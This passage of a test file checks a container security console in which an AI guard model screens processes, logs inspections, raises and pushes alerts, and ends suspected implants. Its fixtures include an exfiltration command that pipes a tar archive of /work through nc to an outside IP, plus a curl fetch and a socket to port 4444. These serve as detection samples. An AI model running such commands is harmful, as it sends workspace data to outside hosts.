		expect(entry?.findings.map((finding) => finding.action?.killed)).toEqual([[beacon.pid], undefined, undefined]);
		expect(entry?.findings[2]?.verdict.advice).toBeUndefined();
		expect(killed.map((item) => item.hostPid)).toEqual([beacon.hostPid]);

		// The log is the project's, not the console's: it stays when the watch is turned off, and a console that
		// starts again reads it.
		await manager.saveConfig(project.id, { enabled: false });
		expect((await manager.listInspections(project.id)).inspections).toHaveLength(1);
		manager.dispose();
		const restarted = useManager(project, decide);
		expect((await restarted.listInspections(project.id)).inspections).toHaveLength(1);
	});

	test("the log keeps the last 500 inspections, and a failed one with its cause", async () => {
		const { decide } = fakeGuard({ screen: () => 0.01 });
		const project = await start(decide);
		// A throw, not a return: the manager is made again below, and the lint takes a call after a return for a misused hook.
		if (!manager) throw new Error("no manager");
		answerControls();
		// A log at the limit already: the oldest entry goes when the next inspection joins.
		const filled: ContainerSecurityInspectionLogEntry[] = Array.from({ length: 500 }, (_, index) => ({
			at: index,
			trigger: "scheduled",
			state: "clean",
			screened: 1,
			judged: 0,
			durationMs: 10,
			model: "old",
			findings: [],
		}));
		writeFileSync(join(containerSecurityDir(agentDir, project.id), "inspections.json"), JSON.stringify(filled));
		await manager.inspectNow(project.id);
		await manager.settled();
		const full = (await manager.listInspections(project.id)).inspections;
		expect(full).toHaveLength(500);
		expect(full[0]).toMatchObject({ trigger: "manual", state: "clean" });
		expect(full.at(-1)?.at).toBe(1);

		// A model that cannot be reached: the inspection is in the log as failed, with the cause, and nothing judged.
		const unreachable: GuardCaller = async () => {
			throw new Error("容器守护模型没有在规定时间内回答。");
		};
		manager.dispose();
		const restarted = useManager(project, unreachable);
		await restarted.inspectNow(project.id);
		await restarted.settled();
		expect((await restarted.listInspections(project.id)).inspections[0]).toMatchObject({
			trigger: "manual",
			state: "error",
			screened: 0,
			judged: 0,
			findings: [],
			error: "容器守护模型没有在规定时间内回答。",
		});
	});

	test("an inspection the interval started is in the log as scheduled", async () => {
		let now = 1_700_000_000_000;
		vi.spyOn(Date, "now").mockImplementation(() => now);
		const { decide } = fakeGuard({ screen: () => 0.01 });
		const project = await start(decide, { aiInspectionSeconds: 60 });
		if (!manager) return;
		answerControls();
		// The first inspection is due thirty seconds after the first sample; the next sample starts it.
		now += 31_000;
		writeSample(2, now, [init()], {});
		await manager.listAlerts(project.id);
		await manager.settled();
		expect((await manager.listInspections(project.id)).inspections).toMatchObject([
			{ trigger: "scheduled", state: "clean", screened: 1, judged: 0, findings: [] },
		]);
	});

	test("the queue and an inspection that reach the same process report it, push it and end it once", async () => {
		// The screen flags the process the rules just alerted on, so the inspection judges it too.
		const { decide } = fakeGuard({
			verdict: () => ({ hackback: 0.95, behaviour: 0.97 }),
			screen: (line) => (line.includes("nc 198.51.100.23") ? 0.9 : 0.02),
		});
		const stranger = makeRecord({
			argv: ["sh", "-c", "tar czf - /work | nc 198.51.100.23 9999"],
			exe: "/bin/sh",
		});
		const project = await start(decide);
		if (!manager) return;
		writeSample(2, 1_030_000, [init(), stranger], evidenceOf(stranger));
		const killed = answerControls();
		// The sample raises the rule alert and queues it; the inspection starts while the queue is on it.
		await manager.listAlerts(project.id);
		const inspection = manager.inspectNow(project.id);
		await manager.settled();
		await inspection;
		const alerts = (await manager.listAlerts(project.id)).alerts;
		expect(alerts).toHaveLength(1);
		expect(alerts[0]).toMatchObject({
			rule: "unknown_origin",
			severity: "high",
			ai: { kind: "hackback" },
			aiAction: { killed: [stranger.pid] },
		});
		expect(alerts[0]?.aiAction?.error).toBeUndefined();
		expect(killed).toHaveLength(1);
		// The rule's own push when it was raised, then one with the verdict and what was done.
		expect(pushed).toHaveLength(2);
	});

	test("the console's own traffic watchdog is screened like everything else and never ended", async () => {
		const { decide } = fakeGuard({ verdict: () => ({ hackback: 0.95, behaviour: 0.97 }), screen: () => 0.9 });
		const watchdog = makeRecord({ argv: ["sh", "-c", TRAFFIC_WATCHDOG], exe: "/bin/dash", comm: "sh" });
		const project = await start(decide, {}, [init(), watchdog]);
		if (!manager) return;
		answerControls();
		const tick = makeRecord({
			argv: ["sleep", "1"],
			exe: "/usr/bin/sleep",
			ppidHost: watchdog.hostPid,
			ppidStart: watchdog.start,
			firstSeenAt: 1_040_000,
		});
		writeSample(2, 1_060_000, [init(), watchdog, tick], evidenceOf(tick));
		await manager.listAlerts(project.id);
		await manager.settled();
		expect((await manager.listAlerts(project.id)).alerts).toHaveLength(0);
		await manager.inspectNow(project.id);
		await manager.settled();
		const status = await manager.status(project.id);
		expect(status.inspection?.hackbacks).toHaveLength(3);
		const { alerts } = await manager.listAlerts(project.id);
		expect(alerts).toHaveLength(3);
		expect(alerts.find((alert) => alert.subject === keyOf(tick))?.ai?.held).toBe("console_owned");
		expect(alerts.find((alert) => alert.subject === keyOf(watchdog))?.ai?.held).toBe("console_owned");
		expect(alerts.find((alert) => alert.subject === keyOf(init()))?.ai?.held).toBe("uncorroborated");
		expect(alerts.every((alert) => alert.aiAction === undefined)).toBe(true);
	});

	test("a suspicious verdict raises a medium alert that is not pushed", async () => {
		const { decide } = fakeGuard({
			verdict: () => ({ hackback: 0.2, behaviour: 0.9, label: "suspicious" }),
			screen: (line) => (line.includes("report-server") ? 0.8 : 0.01),
		});
		const server = makeRecord({ argv: ["node", "/work/report-server/index.js"], exe: "/usr/bin/node" });
		const project = await start(decide, {}, [init(), server]);
		if (!manager) return;
		answerControls();
		await manager.inspectNow(project.id);
		await manager.settled();
		const status = await manager.status(project.id);
		expect(status.inspection).toMatchObject({
			state: "suspect",
			screened: 2,
			judged: 1,
			hackbacks: [],
			suspects: [keyOf(server)],
		});
		const { alerts } = await manager.listAlerts(project.id);
		expect(alerts.map((alert) => [alert.rule, alert.severity, alert.push])).toEqual([
			["ai_verdict", "medium", false],
		]);
		expect(alerts[0]?.reasons).toEqual([{ code: "ai_suspicious", detail: "置信度 0.20" }]);
		expect(pushed).toHaveLength(0);
	});

	test("serves the judgment and inspection endpoints over HTTP", async () => {
		const { decide } = fakeGuard({ verdict: () => ({ hackback: 0.95, behaviour: 0.97 }), screen: () => 0.01 });
		const project = await start(decide);
		if (!manager) return;
		const orphan = makeRecord({ argv: ["sleep", "900"], exe: "/usr/bin/sleep", firstSeenAt: 1_005_000 });
		writeSample(2, 1_030_000, [init(), orphan], evidenceOf(orphan));
		const killed = answerControls();
		server = createServer((req, res) => {
			void handleContainerSecurityApi(req, res, manager, {
				project: () => ({ id: project.id }),
				authorized: () => true,
			});
		});
		await new Promise<void>((resolve) => server?.listen(0, "127.0.0.1", resolve));
		const address = server.address();
		if (!address || typeof address === "string") throw new Error("Missing port");
		const base = `http://127.0.0.1:${address.port}/api/container-security`;
		const post = (path: string, body: object) =>
			fetch(`${base}${path}?projectId=${project.id}`, {
				method: "POST",
				headers: { "content-type": "application/json" },
				body: JSON.stringify({ ...body, projectId: project.id }),
			});

		// The model is a role of the model library: it is not configured here, and such a request is unknown.
		expect((await fetch(`${base}/ai?projectId=${project.id}`)).status).toBe(404);
		expect((await post("/ai", { model: "x" })).status).toBe(404);
		expect((await post("/ai/test", {})).status).toBe(404);

		const judged = (await (
			await post("/judge", { hostPid: orphan.hostPid, start: orphan.start })
		).json()) as ContainerSecurityJudgeResult;
		expect(judged).toMatchObject({ ok: true, key: keyOf(orphan), verdict: { kind: "hackback", trigger: "manual" } });
		expect(judged.alerts[0]?.ai?.kind).toBe("hackback");
		expect((await post("/judge", {})).status).toBe(400);
		expect((await post("/judge", { hostPid: 1, start: 1 })).status).toBe(404);

		// The request answers at once with the status as it is; the result is on the next read.
		const inspected = (await (await post("/inspect", {})).json()) as ContainerSecurityStatus;
		expect(inspected.ai).toMatchObject({ configured: true, enabled: true, model: "Guardian guard-model" });
		await manager.settled();
		const status = (await (await fetch(`${base}?projectId=${project.id}`)).json()) as ContainerSecurityStatus;
		expect(status.inspection).toMatchObject({ state: "clean", screened: 2 });
		expect(status.inspectionRunning).toBe(false);
		const log = (await (
			await fetch(`${base}/inspections?projectId=${project.id}`)
		).json()) as ContainerSecurityInspectionList;
		expect(log).toMatchObject({
			projectId: project.id,
			inspections: [{ trigger: "manual", state: "clean", screened: 2 }],
		});
		expect(status.ai).toMatchObject({ configured: true, enabled: true, model: "Guardian guard-model", pending: 0 });
		// The alert the rules raised was queued for the model on its own; that judgment, not the manual one, acted.
		expect(killed.map((item) => item.hostPid)).toEqual([orphan.hostPid]);
		expect(status.highAlerts).toBe(1);
	});

	test("does nothing while AI is off for the project or no model is behind the guard role", async () => {
		const { decide, calls } = fakeGuard({ verdict: () => ({ hackback: 0.95, behaviour: 0.97 }) });
		const project = await start(decide, { aiEnabled: false });
		if (!manager) return;
		const orphan = makeRecord({ argv: ["sleep", "900"], exe: "/usr/bin/sleep", firstSeenAt: 1_005_000 });
		writeSample(2, 1_030_000, [init(), orphan], evidenceOf(orphan));
		await manager.listAlerts(project.id);
		await manager.settled();
		expect(calls).toHaveLength(0);
		expect((await manager.listAlerts(project.id)).alerts[0]?.ai).toBeUndefined();
		await expect(manager.inspectNow(project.id)).rejects.toThrow("没有启用");
		await expect(manager.judgeNow(project.id, { hostPid: orphan.hostPid, start: orphan.start })).rejects.toThrow(
			"没有启用",
		);
		expect((await manager.status(project.id)).ai.enabled).toBe(false);

		// On again, with the role following a main model that is not there.
		await manager.saveConfig(project.id, { aiEnabled: true });
		setLibraryRole(agentDir, "main", null);
		setLibraryRole(agentDir, "guard", "follow-main");
		const status = await manager.status(project.id);
		expect(status.ai).toEqual({
			configured: false,
			enabled: true,
			model: "",
			pending: 0,
			lastError: null,
			pausedUntil: null,
		});
		await expect(manager.inspectNow(project.id)).rejects.toThrow("没有给容器守护分配模型");
		await expect(manager.judgeNow(project.id, { hostPid: orphan.hostPid, start: orphan.start })).rejects.toThrow(
			"没有给容器守护分配模型",
		);
		expect(calls).toHaveLength(0);
		// A main model behind it: the role resolves to it, and says so.
		setLibraryRole(agentDir, "main", addGuardModel());
		expect((await manager.status(project.id)).ai.model).toBe("guard-model（跟随主模型）");
	});

	test("turning the watch off drops what is queued and scheduled", async () => {
		const { decide, calls } = fakeGuard({
			verdict: () => new Error("容器守护模型没有按要求回答一个 JSON 对象。"),
		});
		const project = await start(decide);
		if (!manager) return;
		const first = makeRecord({ argv: ["sleep", "900"], exe: "/usr/bin/sleep", firstSeenAt: 1_005_000 });
		const second = makeRecord({
			argv: ["curl", "http://198.51.100.9/a"],
			exe: "/usr/bin/curl",
			firstSeenAt: 1_005_000,
		});
		writeSample(2, 1_030_000, [init(), first, second], evidenceOf(first, second));
		await manager.listAlerts(project.id);
		await manager.settled();
		expect(calls).toHaveLength(1);
		await manager.saveConfig(project.id, { enabled: false });
		expect((await manager.status(project.id)).ai).toMatchObject({
			enabled: false,
			pending: 0,
			pausedUntil: null,
			lastError: null,
		});
		await manager.saveConfig(project.id, { enabled: true });
		expect(calls).toHaveLength(1);
	});

	/** An alert pushed after the model's verdict on a process no command started, which connects outside the scope. */
	async function pushedVerdict(config: Partial<ContainerSecurityConfig>) {
		const { decide } = fakeGuard({
			verdict: () => ({
				hackback: 0.95,
				behaviour: 0.97,
				reason: "由目标 10.0.0.5 提供的脚本启动",
				advice: "结束该进程，检查 /work 下新增的文件",
			}),
		});
		const project = await start(decide, config);
		if (!manager) throw new Error("no manager");
		const orphan = makeRecord({
			argv: ["sleep", "900"],
			exe: "/usr/bin/sleep",
			firstSeenAt: 1_005_000,
			sockets: [socket("198.51.100.9:4444")],
		});
		writeSample(2, 1_030_000, [init(), orphan], evidenceOf(orphan));
		answerControls();
		await manager.listAlerts(project.id);
		await manager.settled();
		return project;
	}

	test("an inspection asked for by hand starts at once: the status says while it runs, and one runs at a time", async () => {
		let release = () => {};
		const gate = new Promise<void>((resolve) => {
			release = resolve;
		});
		const { decide, calls } = fakeGuard({
			before: () => gate,
			verdict: () => ({ hackback: 0.95, behaviour: 0.97 }),
			screen: () => 0.01,
		});
		const project = await start(decide);
		if (!manager) return;
		answerControls();
		const tick = makeRecord({ argv: ["sleep", "1"], exe: "/usr/bin/sleep", firstSeenAt: 1_040_000 });
		writeSample(2, 1_060_000, [init(), tick], evidenceOf(tick));
		await manager.listAlerts(project.id);
		let status = await manager.inspectNow(project.id);
		expect(status.inspectionRunning).toBe(true);
		expect(status.inspection).toBeNull();
		// The collector has sampled and the screen is asked; it waits, as a slow model does.
		await vi.waitFor(() => expect(calls.filter((call) => call.kind === "screen")).toHaveLength(1));
		// Asked again while it runs: the same inspection, not a second one.
		await manager.inspectNow(project.id);
		expect(calls.filter((call) => call.kind === "screen")).toHaveLength(1);
		release();
		await manager.settled();
		status = await manager.status(project.id);
		expect(status.inspectionRunning).toBe(false);
		expect(status.inspection).toMatchObject({ state: "clean", screened: 2, judged: 0 });
	});

	test("a pushed alert says what the model concluded, why, what to do about it, and why nothing was ended", async () => {
		const project = await pushedVerdict({ aiAutoKill: false });
		// The rule's own push when it was raised carries no verdict; the next one does.
		expect(pushed[0]?.ai).toBeUndefined();
		const judged = pushed.find((alert) => alert.ai);
		if (!judged) throw new Error("no push carried the verdict");
		// Automatic response is off: the message says so, and what a person should do.
		const markdown = buildContainerSecurityNotification(judged, project.name, 2000).markdown;
		expect(markdown).toContain("**AI 判定**：疑似反制植入（置信度 0.95），未自动结束：项目关闭了自动结束");
		expect(markdown).toContain("**判断依据**：由目标 10.0.0.5 提供的脚本启动");
		expect(markdown).toContain("**处置建议**：结束该进程，检查 /work 下新增的文件");
		expect(markdown).not.toContain("自动处置");
	});

	test("a pushed alert says which processes the console ended on the model's verdict", async () => {
		const project = await pushedVerdict({});
		// The rule's own push when it was raised, then one with the verdict and what was done.
		const acted = pushed.find((alert) => alert.aiAction?.killed.length);
		if (!acted?.aiAction) throw new Error("no push told of an ended process");
		const markdown = buildContainerSecurityNotification(acted, project.name, 2000).markdown;
		expect(markdown).toContain(`**自动处置**：已结束进程 pid ${acted.aiAction.killed.join(", ")}`);
		expect(markdown).not.toContain("未自动结束");
	});
});
